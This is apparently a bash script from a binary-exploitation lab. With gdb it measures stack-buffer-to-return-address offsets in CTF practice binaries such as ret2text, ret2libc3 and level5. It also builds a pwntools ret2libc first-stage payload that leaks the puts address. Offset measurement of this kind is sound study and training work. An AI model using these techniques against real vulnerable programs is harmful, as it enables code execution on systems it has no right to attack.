#!/bin/bash
# 用 gdb 在 gets/read 调用点动态测量 buf 到返回地址的偏移。
# 输出：evidence/01_offsets_gdb.txt
#
# i386 的 main 序言为：and esp,0xfffffff0; add esp,0xffffff80; buf = esp+0x1c
# 因此 offset = ebp+4 - (esp+0x1c)。
set -u
cd "$(dirname "$0")"
EVID=../../evidence
mkdir -p "$EVID"
OUT="$EVID/01_offsets_gdb.txt"
: > "$OUT"

# ret2libc3 的两阶段输入：第一行是泄漏 puts 的 payload
python3 - <<'PY'
from pwn import *
context.arch = "i386"
stage1 = (b"A" * 112 + p32(0x08048460) + p32(0x08048618) + p32(0x0804A018) + b"\n")
open("/tmp/ret2libc3_stage1.bin", "wb").write(stage1)
PY

measure_i386 () {
    local name="$1" bp="$2" input="${3:-/dev/null}"
    {
        echo "===== $name (break at $bp) ====="
        gdb -q -batch \
            -ex "set pagination off" \
            -ex "set confirm off" \
            -ex "file ../../binaries/$name" \
            -ex "break *$bp" \
            -ex "run < $input" \
            -ex 'printf "ebp=%p esp=%p buf=esp+0x1c offset=%d\n", $ebp, $esp, $ebp+4-($esp+0x1c)' \
            -ex 'x/2i $pc' \
            2>&1 | grep -avE "^(Reading|warning: File|Breakpoint 1 at|\[Thread|Using host)"
    } | tee -a "$OUT"
    echo >> "$OUT"
}

measure_i386 ret2text      0x080486AE
measure_i386 ret2shellcode 0x08048593
measure_i386 ret2libc1     0x0804867E
measure_i386 ret2libc2     0x080486BA
measure_i386 ret2libc3     0x0804868A

# level5：read(0, rbp-0x80, 0x200)，返回地址在 rbp+8
{
    echo "===== level5 (break at 0x40057f) ====="
    gdb -q -batch \
        -ex "set pagination off" \
        -ex "set confirm off" \
        -ex "file ../../binaries/level5" \
        -ex "break *0x40057f" \
        -ex "run" \
        -ex 'printf "rbp=%p buf=rbp-0x80 offset=%d\n", $rbp, ($rbp+8)-($rbp-0x80)' \
        -ex 'x/2i $pc' \
        2>&1 | grep -avE "^(Reading|warning: File|Breakpoint 1 at|\[Thread|Using host)"
} | tee -a "$OUT"
echo >> "$OUT"

# ret2libc3 第二次进入 main：连续命中断点两次
{
    echo "===== ret2libc3 (第二次进入 main) ====="
    gdb -q -batch \
        -ex "set pagination off" \
        -ex "set confirm off" \
        -ex "file ../../binaries/ret2libc3" \
        -ex "break *0x0804868A" \
        -ex "run < /tmp/ret2libc3_stage1.bin" \
        -ex 'printf "1st ebp=%p esp=%p offset=%d\n", $ebp, $esp, $ebp+4-($esp+0x1c)' \
        -ex "continue" \
        -ex 'printf "2nd ebp=%p esp=%p offset=%d\n", $ebp, $esp, $ebp+4-($esp+0x1c)' \
        2>&1 | grep -avE "^(Reading|warning: File|Breakpoint 1 at|\[Thread|Using host)"
} | tee -a "$OUT"

echo "[+] 写入 $OUT"
